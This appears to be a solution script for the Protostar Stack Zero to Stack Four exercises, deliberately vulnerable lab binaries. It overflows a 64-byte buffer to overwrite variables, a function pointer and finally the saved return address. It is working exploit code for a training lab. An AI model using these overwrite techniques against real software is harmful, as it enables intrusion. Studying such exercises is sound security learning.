# Protostar, Stack Zero to Stack Four. Run build.sh first, then: python3 stack.py /tmp/lab
import os
import subprocess
import sys
from struct import pack

lab = sys.argv[1]
fill = b"A" * 64                       # exactly the size of the buffer


def address(program, name):            # where a function starts, from the symbol table
    table = subprocess.run(["nm", os.path.join(lab, program)], capture_output=True, text=True, check=True).stdout
    return next(int(line.split()[0], 16) for line in table.splitlines() if line.endswith(" T " + name))


def run(program, typed=b"", args=(), **variables):
    screen, end = os.openpty()         # a terminal instead of a pipe: stack4 crashes before a pipe would be flushed
    subprocess.run([os.path.join(lab, program), *args], input=typed, stdout=end, env=variables)
    os.close(end)
    print(program + ":", os.read(screen, 4096).decode().replace("\r\n", " | ").strip(" |"))


run("stack0", fill + b"A")                                             # any 65th letter
run("stack1", args=[fill + pack("<I", 0x61626364)])                    # "<I": four bytes, the lowest one first
run("stack2", GREENIE=fill + pack("<I", 0x0D0A0D0A))                   # the same, through the environment
run("stack3", fill + pack("<I", address("stack3", "win")))             # a function pointer
run("stack4", fill + b"BBBB" + pack("<I", address("stack4", "win")))   # saved ebp, then the return address
